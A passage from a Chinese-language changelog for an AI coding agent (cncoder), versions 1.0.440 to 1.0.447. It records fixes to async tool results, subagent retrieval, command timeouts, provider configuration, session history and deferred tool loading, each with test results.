靠延迟工具索引按名调用时装载）：

- `memory_search`：检索长期记忆（项目约定 / 关键决策 / 用户偏好 / 踩坑笔记）
- `memory_save`：保存一条长期记忆（一事一条）

两者的真正执行在 **agent 层拦截分派**（executor 不持有记忆存储）；均
`parallelizable(false)` 以确保恒走串行拦截路径。未接入记忆存储的入口返回可读说明。

#### 五、验证

| 项 | 结果 |
| --- | --- |
| `cargo check`（tools / core / gui） | 通过 |
| `cargo test -p cncoder-tools --lib registry` | **20 passed / 0 failed** |
| `cargo test -p cncoder-core --lib test_memory_tools` | **2 passed / 0 failed** |
| 前端 `tsc --noEmit` | 通过 |
| 前端 `vitest AgentViewPanel` | **10 passed / 0 failed** |

---

## [1.0.447] — 2026-10-09

### 异步 tool result 复查修复：别再让「已完成的结果」被一句放弃说明覆盖

对 v1.0.446 的「占位 + 回填」实现做了一次逐行复查，修掉 6 个问题。前 3 个是
**会真的丢结果或永久卡住占位**的缺陷，都在 `async_tool.rs`：

| # | 问题 | 后果 | 修复 |
| --- | --- | --- | --- |
| 1 | `poll()` 不回收过期任务，`max_wait` 只在收尾等待时生效 | 模型还在正常迭代时，一个跑满 600s 的任务会永远挂在登记表里，那条占位 tool_result 一直停在「后台执行中」 | `poll()` 末尾合并 `drain_expired()` |
| 2 | `wait_settle()` 一上来就 `if !has_blocking() { return }` | 后台命令**已经跑完但还没被 poll** 时直接返回空，随后调用方的 `abandon_all` 把它报成「未完成即被放弃」，**真实结果被覆盖** | 先无条件 `poll()` 一次，有结果直接返回 |
| 3 | `abandon_all()` 无条件把任务写成「放弃」 | 任务在「上次轮询」与「本次放弃」之间刚好跑完，结论被丢弃 | 放弃前先 `try_collect()`，已完成就用真实结果 |

后 3 个是收尾语义与文案问题：

4. **收尾只清理阻塞型任务**：后台长期命令（`blocking=false`）的占位会带着
   「结果会在完成后自动回填」的承诺留在历史里，而回填再也不会发生。
   新增 `settle_all_async_tools()`，收尾/取消/错误退出/提前自停共 9 个退出点
   一律收口；`non-blocking` 的放弃文案另加「该后台进程可能仍在继续运行」。
5. **收尾重入循环会误放弃阻塞型任务**：`wait_settle` 可能先捞到非阻塞结果，
   此时若就此收尾，仍在飞的子代理批次结论会被一起放弃。改为 `while` 循环，
   以「登记表是否变短」判断是否值得继续等；且**只有阻塞型结果才重入主循环**
   —— 不为一个「dev server 已启动」再烧一整轮推理。
6. **提醒文案不分成败**：把「等 600 秒没等到、已放弃」写成「[后台任务完成]」
   会让模型误以为拿到了结论。现在区分 `完成 / 失败 / 未完成即放弃` 三种措辞，
   非成功时改用「请换一种可行方式重新获取」而非「不要重复派发」。

另有三处改进：

- `apply_async_completion` 的事件从 `try_send` 改为 `send().await`。`event_tx`
  是有界通道，队列满时 `try_send` 会静默丢弃 `ToolCallFinished`，而占位阶段
  刻意没发过它 —— 丢掉就意味着前端那张工具卡片**永久转圈**。
- 后台看护回填补上真实耗时（此前 `duration_ms` 恒为 0）；`poll_async_tools`
  在「只有进度推进」时也返回 true，避免长时间分批返回的子代理被
  「产出感知超时」误判为卡死。顺带删掉 `maybe_spawn_background_watch` 上
  重复残留的一段旧文档注释。
- `AgentStreamEvent::ToolExecuted` 新增 `async_pending` 标记：CLI 在派发瞬间
  原本打印「**[✅ 成功] run_subagents_parallel 执行完成**」，紧接着又打印
  「已派出 N 个子代理」——自相矛盾。现在占位阶段打印
  「`[⏳ 已转入后台] … 完成后自动回填结果`」，真的跑完才打印「执行完成」。

### 验证

| 项 | 结果 |
| --- | --- |
| `cargo test -p cncoder-core --lib` | **2020 passed / 0 failed** |
| `cargo test -p cncoder-core --test integration` | **59 passed / 0 failed** |
| `cargo test -p cncoder-tools --lib` | **528 passed / 0 failed** |
| `cargo test -p cncoder-tools --tests` | **9+10+20+6+5+8+2 全通过** |

新增 4 条回归测试，其中 3 条（问题 1/2/3）**一次性做了有效性验证**：把三处修复
同时退回后，三条测试精确失败于各自的断言（`poll_reclaims_expired_task_during_normal_iteration`
/ `wait_settle_collects_finished_non_blocking_task` / `abandon_all_keeps_result_of_already_finished_task`），
恢复后 12/12 稳定通过。

> 注：`cargo test -p cncoder-tools --lib` 首次合并跑出现 3 条失败且耗时 410s
> （单独重跑 42s、528 全绿）—— 仍是并发负载抖动，非本次改动引入。

## [1.0.446] — 2026-10-08

### 真异步 tool result：主流程不再被最慢的子代理阻塞

`run_subagents_parallel` 此前 `await` 到整批结束才返回（会话实测 `duration_ms=299908`，
主流程冻结约 5 分钟）。本版改为「**占位 + 回填**」，在不触碰 provider 协议的前提下
做到「结果一好就进上下文」。

#### 一、为什么以前做不到

OpenAI 兼容协议下，assistant 的一条 `tool_call` 只能对应**一条** `role=tool` 消息，
无法把结果拆成多条先后发给模型。但**那条消息的内容可以随时改写** —— 这就是本版的
立足点：

1. 工具立刻返回带 `AsyncPending` 标记的占位结果，主循环马上继续（模型去做别的事）；
2. 后台任务完成时，把**同一条** tool_result 的内容就地替换为真实结果，
   并攒一行提醒注入下一轮 prompt。

#### 二、落地范围

| 场景 | 改动 |
| --- | --- |
| `run_subagents_parallel` | 整批移入后台任务，工具立即返回；批完成时回填完整聚合结果 |
| 批内单个子代理完成 | 通过进度通道就地刷新为「已完成 k/N + 各自结论首行」，**谁先完成谁先可见** |
| 后台 `run_command` | 结果（退出码 + 输出尾部）回填到该次调用 —— 此前只进 GUI 事件，模型无从知晓成败 |
| 本轮收尾 | 仍有阻塞型后台任务时有界等待再收尾；后台长期命令登记为 `blocking=false`，永不卡住收尾 |

#### 三、新增模块与关键点

- 新增 `crates/cncoder-core/src/async_tool.rs`：`AsyncToolRegistry`（登记 / 轮询 /
  收尾等待 / 放弃）、`AsyncToolOutcome`、`AsyncProgressItem`；任务带有
  `max_wait` 与 `blocking` 两个约束，保证**有界**。
- `ToolExecutionResult` 新增 `async_pending: Option<AsyncPending>` 与
  `with_async_pending()`（全仓 literal 构造仅 5 处，改动面极小）。
- `finalize_tool_call` 是唯一收口点：占位阶段只落地占位文本与 GUI 结果，
  **不发** `ToolCallFinished`（前端卡片保持"运行中"），完成时再发真实耗时与正文。
- 取消 / 收尾放弃时把占位改写成可读说明，绝不给模型留一句「后台执行中」。

#### 四、测试

| 项 | 结果 |
| --- | --- |
| `cargo test -p cncoder-core --lib` | **2016 passed / 0 failed** |
| `cargo test -p cncoder-tools --lib` | **528 passed / 0 failed** |
| `cargo test -p cncoder-core --test integration` | **59 passed / 0 failed** |

新增 9 条测试，主链路两条**已做有效性验证**：
- 去掉回填 → 精确失败于「占位内容应被真实结果替换，实际: 占位：后台执行中」；
- 去掉进度吸收 → 精确失败于「整批未结束也应先看到已完成的 1 个」。

## [1.0.445] — 2026-10-08

### 子代理结论取回链路修复：打通 read_tool_result 最后一环

对 2026-10-08 20:48 会话（9704 条事件）做子代理执行链路复查，发现并修复一个**让子代理
结论彻底取不回**的断链 bug。

#### 一、会话实证

- 该会话调用 `run_subagents_parallel` 两次：第一次因模型漏传 `tasks` 被参数校验拒绝；
  第二次成功，但 `duration_ms=299908` —— 整批**阻塞主流程整整 5 分钟**。
- 批结束后返回 `[SUBAGENT_BATCH]`，4 份子代理结论各自压缩为「摘要 + 一行取回索引」。
- **真 bug**：模型随即连发 **4 次 `read_tool_result({"id": "<uuid>"})` 全部失败**，
  原因是 `'tool_call_id' is a required property` → 4 份完整结论**一份都没取回**。

#### 二、两项要求的现状核对

- **要求一「子代理派出后要看到执行进度」：已实现。**
  - `SubagentStep`：运行期每轮工具调用一条（如「explore-2：正在 read_file …」），不落盘。
  - `SubagentProgress`：每份结论完成即上报一条，**持久化**。
  - 采集循环用 `join_next()` + `while collected.len() < total`，**完成一个 emit 一个**，
    不在批末统一发 —— GUI/CLI 能实时看到「谁先完成」。
- **要求二「谁先完成就先反馈主流程」：按协议约束做「等效实现」，本轮修复其最后一环。**
  - OpenAI 兼容协议下一轮 的 `tool_result` 只能是单条消息，无法把一条工具调用的结果拆成
    多条先后发给模型；真流式需要 provider 支持异步 tool result（协议层变更）。
  - 现采用等效实现：每份子代理结论**完成即写** `tool_result_store`（键 = 子代理自身 UUID），
    父层给「摘要 + 取回索引」，模型随时可单份取回，不必等批末。
  - 断链点：取回提示写的是 `id=...`，而 `read_tool_result` 的参数名是 `tool_call_id`
    且 schema 声明 `additionalProperties: false` → 模型按提示传 `id` 被硬拒。

#### 三、修复内容

- `executor.rs`：`execute_read_tool_result` 现接受 `tool_call_id` **或** `id`（二者等价、
  向后兼容）；两者都缺时返回可读错误，而非被 schema 直接拒绝。
- `registry.rs`：schema 增加 `id` 属性、移除 `required: ["tool_call_id"]`，描述点明
  「工具调用 ID 或子代理结论 UUID」。
- `agent.rs` / CLI `main.rs`：取回提示统一改成 `tool_call_id=...（id 为等价别名）`，
  从源头消除「提示里的参数名 ≠ 工具参数名」这一错配。
- 回归测试 `test_read_tool_result_accepts_id_alias` 覆盖三种情形：`id` 可取回 /
  `tool_call_id` 仍可用 / 两者都缺给出可读错误。已做有效性验证：临时退回别名实现后
  精确失败于「按 id 取回应成功」，恢复后通过。

#### 四、验证

| 项 | 结果 |
|---|---|
| `cargo test -p cncoder-tools --lib` | **527 passed / 0 failed** |
| `cargo test -p cncoder-core --lib` | **2005 passed / 0 failed** |
| `cargo build -p cncoder-cli` | 编译通过 |

> 已知上限（本版未改）：`run_subagents_parallel` 仍会阻塞到整批结束才返回汇总。
> 彻底消除「被最慢子代理拖住」需要 provider 层的异步 tool result 支持，已在后续版本规划。

## [1.0.444] — 2026-10-08

### run_command 频繁中断修复：超时不再硬杀进程，转后台继续执行

#### 一、真正的根因：时限判定此前几乎从未生效

用户反馈「run_command 的命令经常出现中断」。排查发现三条时限判定
（用户 `timeout_ms` / `MAX_FOREGROUND_WALL` / 空闲超时）都写在 `execute_run_command_streaming`
的 `select!` 里一个 `sleep(1s)` 分支中。

**`select!` 每轮循环都会重建所有分支的 future** —— 别的分支（最常见：stdout 读到一行）
一旦先完成，那个 `sleep(1s)` future 就被 drop，**1 秒计时归零重来**。于是对
**持续输出**的命令（编译进度条、带进度条的测试、`ping`），该分支永远等不满 1 秒：

- `user_timeout` 到期不触发
- `MAX_FOREGROUND_WALL = 600` 同样形同虚设
- 只有空闲超时碰巧能用（空闲时本就没输出，sleep 能跑满）

实测证据（每秒输出一行的循环 + `timeout_ms: 500`）：修复前跑满 **30.16 秒**才返回且
`bg_id=None`（时限完全没触发）；修复后 **517 毫秒**返回、`bg_id=Some(1)`、进程仍存活。

**修复**：三条判定全部移入**已存在的 100ms `tick` 分支** —— `tokio::time::interval`
跨循环累积计时，不受 select 分支抖动影响。

#### 二、超时语义：硬杀 → 移交后台

| 层 | 位置 | 修复前 | 修复后 |
|---|---|---|---|
| 用户显式 `timeout_ms` | executor.rs | **`terminate_tree()` 硬杀整棵进程树** | 移交后台，进程继续跑 |
| 非流式默认超时 | executor.rs | 生产 `command_timeout_secs=120` 偏短 | 下限抬到 **180s** |
| `MAX_FOREGROUND_WALL` | executor.rs | 600 秒 | **180 秒** |

- 模型显式传 `timeout_ms` 后被硬杀，只看到「命令执行超时，已终止」，无法得知命令其实
  已跑完 99% —— 这是用户感知「经常中断」的直接来源。
- `MAX_FOREGROUND_WALL` 原为 600 秒，意味着持续输出的长命令要占住 agent 整整 10 分钟
  才转背景，期间用户无法插话、agent 无法推进下一步。
- 非流式路径走 `spawn_blocking` 无法中途移交，故只抬高其默认下限（模型显式传值仍按
  其本意生效，不被改写）。

#### 三、轮询 120s → 60s，且结束不再静默

- `agent.rs` 看护任务间隔 **120s → 60s**；静默容忍 5 → **10** 次（间隔减半但总时长仍约
  10 分钟，判定标准不变）。
- **进程结束时主动推送退出码 + 输出尾部**（原为静默 `return`，用户无从判断命令成功还是
  失败）。与「不中断」配套：既然不终止，就得让用户看得见最终结果。确属卡死才 kill。
- 提示语改为「进程未被终止，仍在继续运行」+「每 60 秒自动检查一次」，避免模型误以为
  命令已死而重复发起同一个命令。

#### 四、工具 schema 同步

`run_command` 的 `timeout_ms` 描述原为「超时毫秒」，容易被模型理解为「到点就杀」。
改为明确说明这是「等多久后转后台而非杀掉」，并建议长任务省略或设大。

#### 验证

- 新增 3 条回归测试，其中主测试**已做有效性验证**：把修复临时退回硬杀实现后精确失败于
  「期望提示转入后台执行，实际: 命令退出码: 1」，恢复后 3/3 稳定通过。
- 测试素材用**纯计算的每秒输出一行循环**而非 `ping` —— `ping` 依赖 ICMP，沙箱/容器内
  可能立刻退化为退出码 1，使测试随机失败。
- 全量：tools lib **526** / tools 集成 **9+10+20** / core lib **2005** / core 集成 **59**
  零失败。

## [1.0.443] — 2026-10-07

### 推理模型思考输出修复 + Provider 切换/插话/LLM 设置四项修复

本轮修复 4 个用户实测报告的运行期缺陷。

#### 一、space-bunny 等推理模型「仅工具调用轮次没有思考输出」（Bug 4）

**现象**：使用 `stealth/space-bunny-alpha` 等推理模型时，模型返回工具调用的那些轮次
只看到工具卡片，完全看不到思考过程。

**根因**：这类推理模型在「只返回工具调用」的轮次里，把完整 reasoning 放在**最后一个
chunk 的 `choices[].message.reasoning_content`**（而非逐 delta 流式下发的
`delta.reasoning_content`）。而 `collect_stream` 只读取 `choice.delta`，且 `StreamChoice`
结构体没有 `message` 字段 —— serde 对未知字段静默忽略，于是这段思考被整体丢弃。
（这与非流式响应 `ChatResponse.choices[i].message.reasoning_content` 的形状一致。）

**修复**：
- `OpenAiSseStream`（`provider.rs`）解析每个 chunk 时，用 raw JSON 兜底提取
  `choices[0].message.reasoning_content`（及 `reasoning` 别名），**仅当 delta 阶段完全无
  思考时**并入 `delta.thinking`，避免与已流式下发的思考重复。`extract_stream_thinking`
  照常把它下发为 `Thinking` 事件，思考块渲染在工具卡片上方。
- `collect_stream` 累计思考文本存入 `last_inference_reasoning`，`step_infer` 写入助手消息的
  `reasoning_content`（此前 `assistant_with_tools` 恒为 `None`，思考从不持久化）。
- 新增回归测试 `test_sse_stream_maps_final_message_reasoning_to_thinking`。

#### 二、小红书 LLM 设置保存失败 / 正常可用却显示「未连接」（Bug 1）

**现象**：GUI 里通过「修改」保存小红书 provider 总是失败；但直接改 config 文件后模型能正常
工作，且工作时右下角却显示红色「未连接」。

**根因**：小红书 provider 的 `model` 字段是过时值 `glm-5.3-flash`（该模型实际不存在），
真实可用模型是 `dots3-note-prev`（在 `available_models` 中）。GUI 校验「默认模型必须在模型
列表中」失败 → 无法保存；连接测试用不存在的模型 → 误判失败；`health_check` 只按
`available_models` 匹配 provider → 匹配不到而误报「未连接」。

**修复**：
- `Settings.tsx`：默认模型不在 `available_models` 时自动并入；连接测试改用真实可用模型。
- `lib.rs` `health_check`：provider 匹配同时按 `available_models` **或** `default_model`。

#### 三、Provider 自动切换提示每轮刷屏（Bug 2）

**现象**：任务运行中因模型无输出自动切换 provider 后，**每轮迭代**都提示
`provider 切换：X → Y（原因：…），将重发约 N input tokens`。

**修复**：`step_infer` 新增 `last_failover_notice` 去重 —— 同一 from→to 切换只提示一次，
fallback 解除时清空。

#### 四、任务执行中间「插话」指令未执行（Bug 3）

**现象**：任务执行中间插话，界面显示发送成功，但指令没有被执行。

**根因**：插话软中断只在迭代边界与工具调用后消费；若插话在最后一轮推理期间到达，
agent 直接进入收尾 `return`，错过消费点，指令残留队列永不执行。

**修复**：`Responding` 收尾前检查 `pending_count>0`，若有未消费软中断则重新进入主循环执行。

#### 验证

- `cargo check -p cncoder-core` 通过；SSE 推理映射测试 3/3 通过（含新增回归测试）。

## [1.0.442] — 2026-10-07

### 对话历史恢复 + todo 状态同步修复 + CLI 独立配置 Provider

#### 一、修复：本项目之前的对话历史「消失」

**现象**：在 GUI 打开某项目，右上角回放按钮下方的「对话历史」下拉里看不到该项目
之前的会话；换项目同理。实测用户库 139 条会话中只有 4 条可见。

**根因**：不是「按项目隔离」没实现，而是 **v1.0.438 只给新会话写 `project_root`
字段，从未给存量会话补**。139 条里 99 条老会话根本没有这个 key，于是全部被判为
「不归属任何项目」而隐藏 —— 数据完好，只是无法确认归属。

**修复**：
- 新增 `resolve_project_root()`：顶层 `project_root` → `config.root_path` →
  `config.working_dir` → `None`。老会话的 `config.root_path` 一直记着项目根绝对路径
  （实测 novel_reader 21 条、csip-php 25 条、xuebabaohe 10 条…），可直接作为归属依据。
- `list_by_project` 增加**惰性回填**：仅当索引中仍存在未归属记录时才全量扫描重建，
  同进程内只做一次（原子标记）。**回填只重建索引，不改写用户的 JSON 文件**。
- 保持既定语义：无法确认归属就不展示，而不是猜一个项目误挂。

**两处踩坑（均由测试暴露）**：
- 回填必须**归一化**：`config.root_path` 是原始写法 `E://develop//beta`，查询侧用
  `normalize_project_root()`（正斜杠 + Windows 小写）。不归一化则索引写入与查询
  永远对不上，第一次实现即因此失败。
- 回填判据不能用「未归属计数 == 0」：索引整体为空时该值同样是 0，会导致回填被永久
  跳过。改为 `assignment_stats() -> (total, unassigned)`，`total == 0` 也要扫。

#### 二、新增：工具栏「会话历史」显示全部会话并标注项目文件夹名

用户要求顶部工具栏那个入口能看到**所有**会话，且每条前面标出所属项目文件夹。
此前它与聊天面板下拉共用同一个按项目隔离的列表，无法查看其它项目的会话。

- 新增 `list_all_sessions` 命令（跨项目全量）；聊天面板的「对话历史」下拉仍走
  `list_sessions`，保持按项目隔离，两者语义明确分离。
- `SessionMetadataFront` 增加 `project_folder` 字段（从 project_root 取末段）。
- `useSessions(scope)` 按 `current | all` 选择后端命令，有测试钉死两个入口不会串。

#### 三、修复：任务收尾反复续写（Goal Gate 拦不住已完成的任务）

**现象**：任务快收尾时才发现已完成步骤没被标记为 completed，随后出现
`[Goal Gate] 任务可能未完成，注入续写提示（第 2/12 次）`，模型反复重写同一状态，
用户感觉「任务收不住尾 / 重复收尾」。

**根因**：`agent.rs` 中 `task_step_statuses` 的赋值被嵌在 `if steps_changed` 内 ——
**只有任务描述文本变化时才提交**。而收尾阶段模型只改 status 不改描述
（把 N 项全标 completed 正是如此），于是 statuses 算对了也被静默丢弃，
而工具回执照样打印 `[x] ×N`，模型据此以为写成功了。

后果链：持久状态永久停在旧值 → `extract_todo_write_status()`（Goal Gate 判定唯一
数据源）永远算出「进行中 1」→ 每轮强总结都被拦；同时 `task_current` 被单独更新，
造成**进度条显示 6/6 而 gate 说 5/6** 的自相矛盾，模型因此开始反过来推理框架语义。
实测事故会话中模型连续重写 8 次全部无效。

**修复**：描述与状态是两个正交维度，任一变化都提交。另补：
- `merge:false` + 空数组 = 显式清空任务列表（此前静默 no-op，模型「清空以解除拦截」
  的意图完全无效）。
- `todo_write` 回执说明语义：merge 模式明确告知「以下为本次提交的变更项，完整列表以
  任务进度为准」，避免把局部回执误读成全量。

**测试有效性**：把修复退回 `if steps_changed` 后，新测试精确失败
（`in_progress` 未变 `completed`），确认测试不是白写的。

#### 四、新增：CLI 可独立配置 LLM Provider（不再依赖 GUI）

**缺口**：CLI 此前只能读配置、切默认模型标量，**没有任何创建 provider 条目的路径** ——
`config set general.default_provider X` 能改默认值，但 X 这个条目根本不存在。
只安装 CLI 的用户因此配不出可用的大模型，必须先用 GUI 配好。

**实现**：
- 把 GUI 的 160 行编排逻辑抽到 `cncoder_core::provider_config` 纯函数层
  （upsert / remove / reorder / 校验 / 清洗），GUI 改薄封装、CLI 直接复用 ——
  GUI 侧编码了 6 处历史修复（模型列表清洗、api_keys 小写化、重命名迁移 key、
  设 env 时清明文、三段式定位等），复制两份必然漂移。
- 新增 `cncoder provider list|show|add|remove|use|reorder|test|path`
  及会话内 `/provider` 命令。
- **API Key 刻意不提供明文命令行参数**（会进 shell history 与进程列表）。
  三条路径：`--api-key-env`（默认）/ `--key-source prompt`（隐藏输入）/
  `--key-source plaintext --api-key-stdin`（管道绕 argv，且须 `--yes` 显式授权）。
  所有回显经掩码脱敏。

**顺带修复的既存缺陷**：
- `create_provider_from_entry` 用 `std::env::var` 而 `get_api_key` 用
  `env_var_current`（带 Windows 注册表兜底）—— 两者不一致导致「GUI 说有密钥、
  CLI 说没有」，且 Windows 上刚 setx 的变量读不到。已统一。
- `provider_doctor` 模块**从未在 lib.rs 注册**，是事实上的死代码，字段腐化无人察觉。
  导出后一次性暴露：缺 `cancel_token` 字段、`test_connection` **发空模型名**
  （服务端一律回 400）、`has_error`/`has_warning` 赋值后从未读取。均已修复。
- `--config` 只影响读不影响写：`save()` 恒写用户目录而 `find_config_file()` 项目级优先
  → 在含 `.cncoder/` 的项目里「改了却不生效」。CLI 侧改为按 `--scope` 选路径并打印
  实际写入路径。
- 删除 provider 时按大小写不敏感清理明文密钥（此前只 try-remove 两种形式，
  变体残留等于「删了条目却把密钥留在磁盘上」）。

**实测**（`cncoder provider test` 发真实请求）：
AMD-free（`developer.amd.com.cn/radeon/api/v1`）与 OpenRouter 均验证可用。

#### 五、修复：provider 编辑弹窗点遮罩即消失（数据丢失级）

**现象**：编辑提供商时点击弹窗外的灰色遮罩，整个弹窗消失 —— 编辑到一半的地址、
密钥、模型列表全部丢失且无任何确认。

**修复**：遮罩层移除 `onClick`，内容区移除随之失效的 `stopPropagation`。
弹窗内原本就没有「取消」按钮，关闭入口唯一（右上角）。

全项目扫描确认：11 处模态框遮罩中**仅此一处**写了「点遮罩关闭」，其余本就没有
该行为。

#### 六、新增：provider 环境变量即时校验 + 根目录清理

- 设置里填写环境变量名时**即时检查该变量是否存在并显示结果**（此前只有点「获取模型
  列表」或「测试连接」才会去读，反馈链路太长，变量名拼错要等测试才发现）。
  走 `get_env_var`（含 Windows 注册表兜底，故已运行的进程也能读到刚 setx 的变量，
  无需重开终端）。留空使用标准名时显式说明「实际检查的是哪个变量名」。
- 根目录清理：删除 17 个历史 CLI zip、pdb 调试符号、过期构建日志、MCP 快照、
  两个空目录；旧 zip 与 procdump 工具移入 `nouse/`。
  `resources/bin/rg.exe` 经核实为 `resolve_bundled_ripgrep` 硬依赖，保留。

#### 七、修复：read_file 读目录被误判为「权限不足」导致反复弹权限框

**现象**：模型调用 `read_file` 传了一个**目录**路径（如 `E:/develop/novel_reader/lib`），
立即弹出权限对话框。用户点「加入白名单」授权后**依然失败**，Agent 重试再弹 ——
实测一个会话里弹了 8 次，只有 1 个 read_file 真正完成，第 3 次还触发了 Doom Loop。

**根因**：Windows 上 `fs::read` 读目录返回 `EACCES`（errno 13，实测确认），
被 `is_permission_denied_io` 判定为「权限不足」→ 抛 `PermissionDenied` → 弹权限框。

**关键澄清**：这与沙箱、权限模式**都无关** —— 切到全权模式照样弹。用户观察到的
「路径在项目根内 / 已切全权 / 白名单无效」三个细节都与根因无关，实际是同一个
误分类：把「拿目录当文件读」当成了权限问题，于是把用户引向改 ACL / 加白名单，
而任何授权都不可能让 `fs::read` 成功读一个目录。

**修复**：在读之前用 `is_dir()` 前置判断，报「这是一个目录，不是文件」并顺带
列出目录内容（模型无需再探一次），同时指引改用 `list_directory` /
`search_files`。**不再归类为 PermissionDenied**。

回归测试锁死两件事：① 读目录不得抛 `PermissionDenied`；② 真实文件读取不受影响。
另记录一个必须知道的事实：`is_permission_denied_io` 只看 `ErrorKind`，**分不清**
「读目录」与「真权限不足」—— 故修复只能在调用侧前置拦截。

#### 八、修复：「加入白名单」默认只放行单个文件导致反复申请

**现象**：点「加入白名单」后，Agent 读同目录的其它文件仍会弹权限框，
看似白名单功能无效。

**根因**：`ChatPanel.tsx` 的 `suggestedPath` 直接取工具参数里的 `file_path`，
即**单个文件**。白名单机制本身工作正常（`allow_path` + `E:/dir/**` 目录通配
均支持），但默认值粒度过细，与用户点「白名单」的意图（免去反复确认）不符。

**修复**：默认值**提升到所在目录通配**（`E:/proj/lib/main.dart` → `E:/proj/lib/**`），
一次授权覆盖该目录后续所有读写。用户仍可手动改回具体文件或 `*.ext` 后缀匹配。

#### 九、改进：工具失败诊断

- `search_files` 只传 `file_pattern` 时的报错原先笼统称「缺少必需参数 pattern」，
  模型读不懂两者语义差异，实测**连发两次完全相同的错误调用**。现在显式点破
  `file_pattern` 是「限定范围的文件过滤器」而非检索目标，schema 描述同步标注。

## [1.0.441] — 2026-10-07

### 指令排队重构 + 系统提示词「先弄清要做什么再动手」

#### 一、修复：排队指令的「已发送」假象（GUI）

**现象**：任务执行中发送指令后，排队条右侧过一会儿自动亮起绿色「已发送」，
但对话区没有该条消息、LLM 也没有任何回应。

**根因**：`已发送` 状态由「Agent 运行期是否产出了新事件」推断——运行期事件持续
不断，**任何**排队项都会被立刻误判为已发送；而真正的投递通道
`queue_user_steer` 只把消息注入模型上下文，**不 emit 用户事件**，于是状态亮绿
却既无气泡也无回应。

**修复**：排队状态改为**只由真实动作驱动**，并把队列的唯一可信源收敛到前端——
插话成功才算已发送，自动发送中显示「发送中」，失败显示「发送失败」，任务结束
自动发送后移除该条目。删除「事件推进即已发送」的误判逻辑。

#### 二、新增排队指令的编辑与排序能力

- **撤回**（独立按钮）：把排队指令退回输入框重新编辑；输入框已有内容时不覆盖，
  仅提示，避免丢失正在写的草稿。
- **插话**（独立按钮）：把该条立即注入正在运行的任务（软中断），并在对话区
  **立即乐观渲染用户气泡**——「已发送」可见、LLM 实际回应；后端 E4 兜底重发按
  文本去重，避免重复发送。
- **拖动排序**：每条排队指令左侧新增手柄，可拖动调整发送顺序。
- **默认行为不变**：运行中直接发送的消息进入队列，等当前任务结束后**按序自动
  发送**，无需任何按钮。

排队面板交互约定：插话仅发送文本（不支持携带图片），默认「任务结束自动发送」
路径完整保留图片。

#### 三、系统提示词：新增首条工作原则

合并「先弄清要做什么再动手」：接任务先想清四件事（真正要解决的问题 / 最终交付物
/ 必须遵守的限制 / 完成标准）；信息不足先自查（上下文 / 文件 / 工具），能查清就
别问，只有确需且查不清、或涉及个人偏好时才一次集中提问并说明影响；小歧义取最
稳妥、改动最小、可撤销的方案并写明假设；复杂任务执行前先输出「理解的目标 /
交付物 / 关键限制 / 验收标准 / 当前假设」；用户纠正后立即以新要求为准重核范围；
简单任务直接做，不为守流程机械提问。原「修 bug 先找根因」等原则保留顺延。

---

## [1.0.440] — 2026-10-07

### 按需加载工具 + 输入缓存命中加固

上一版「你好」就要 ~9300 token，实测约七成是工具 schema + 使用指南。本轮
把低频工具改成**按需加载（延迟工具）**，并修掉一处会让前缀缓存整段失效的隐患。

#### 一、延迟工具机制：7 个低频工具不再每轮占输入

判据（用户原则）：**高频必用 → 核心集；低频但必要 → 延迟池；OS 命令能方便
替代 → 根本不做工具。**

核心集（每轮带完整 schema，7 个）：`read_file` `write_file` `edit_file`
`search_files` `list_directory` `run_command` `todo_write`

延迟池（仅在系统提示词 `<deferred_tools>` 索引留一行「名字 + 一句话用途」，
模型按名字调用时由执行器**当场装载并立即执行**，不额外多一轮，之后照常可用，
7 个）：`script` `web_search` `web_fetch` `read_tool_result`
`list_sessions` `read_session_history` `run_subagents_parallel`

收益：每轮输入 token 从 ~9300 降到 ~6000，对话越长省得越多；需要联网 / 跑
脚本 / 翻历史会话时能力一个不少。

实现要点：
- 注册表新增独立「延迟池」，`with_deferred()` 标记的工具停在这里，不进
  `visible_to_llm()`，故不进模型工具清单与每轮 context。
- 执行器 `execute_inner` 识别延迟工具名 → `take_deferred()` 当场移入活跃表
  并执行；装载那一刻把该工具的完整说明随本次结果一次性补发给模型（之后
  该工具已在清单里，无需再补）。
- 装载推进 `registry.deferred_generation`，agent 侧 `sync_deferred_tools()`
  据此把新工具补进 `self.tools` 并解锁快照 —— 接受**一次有意识**的
  prompt-cache miss（与 MCP 工具晚注册同套处理），之后清单重新稳定。

#### 二、回答用户三个疑问

1. **子代理只能 GUI 用？** 否。CLI 的 `main.rs` / `provider_factory.rs` 早已
   调用 `register_subagent_tools()`，registry.rs 里「CLI 未接线」的注释是
   **历史遗留错误**，已改正。
2. **会话集只有 GUI 用？** 是的，且不合理。CLI / server / headless 三处
   `session_history_searcher` 原先全是 `None`，导致那两个工具在 CLI 上
   **根本不存在**。v1.0.440 给 CLI 接上 `SessionStoreSearcher`（存储初始化
   失败降级到临时目录），两个入口一视同仁。headless 仍保持 `None`（自动化
   场景不需要交互式翻历史，保持轻量）。
3. **不常用工具能否按需加载？** 能，且是本轮最大收益点（见上）。

#### 三、输入缓存命中加固

发现并修复一处会让前缀缓存整段失效的隐患：

- `system_prompt_section()` 原先直接遍历 `HashMap` 拼接工具指南，迭代顺序
  不确定 → 同一份工具集在不同进程/会话里拼出**字节序不同的 Tier1**。Tier1 是
  前缀缓存最前面那块，它一变，后面 system / tools / 历史三段缓存整体失效。
  改为**按工具名排序**后再拼接，任何机器上产出的 Tier1 字节完全一致。
- 延迟工具索引段同样要求字节级确定（按名排序），并有 `system_prompt_section_is_byte_stable`
  / `deferred_tools_section_is_byte_stable_and_compact` 两个测试钉死。

#### 四、护栏测试同步更新

`core_builtin_tool_inventory_is_frozen`（核心 7）与 `deferred_tool_inventory_is_frozen`
（延迟 7）分别钉死两套清单；`deferred_tool_loads_into_active_set` 锁死「装载
契约」（只进不出 = 把工具永久藏起来，模型会一直拿到『工具不存在』）。

数量演变：14（v0.1.0）→ 99（2026-09-11 失控）→ 13（v1.0.405）→ 17 → 14
（v1.0.439）→ **核心 7 + 延迟 7 = 14（现在，但每轮只背 7 个）**。

#### 五、修复：命令被中断后「已用 Ns」不再消失

长耗时工具执行期间卡片显示「已用 Ns」且每秒递增；但被**中断**（用户点停、
或前端超时兜底把残留 running 卡片标成 `interrupted`）后，时间会消失，只剩一句
「已中断」—— 用户恰恰在这时最想知道「到底跑了多久」。

根因：`interrupted` 卡片没有后端回填的 `duration_ms`（`tool_call_finished` 只在
成功/失败时才带），而 `ChatPanel.tsx` 的 `useElapsedSeconds` 在「非运行」态若拿
不到真实耗时就退回 `undefined`，时间守卫随即把它藏掉。

修复：冻结态若无真实 `duration_ms`，**保留运行期定时器最后一拍已显示的秒数**
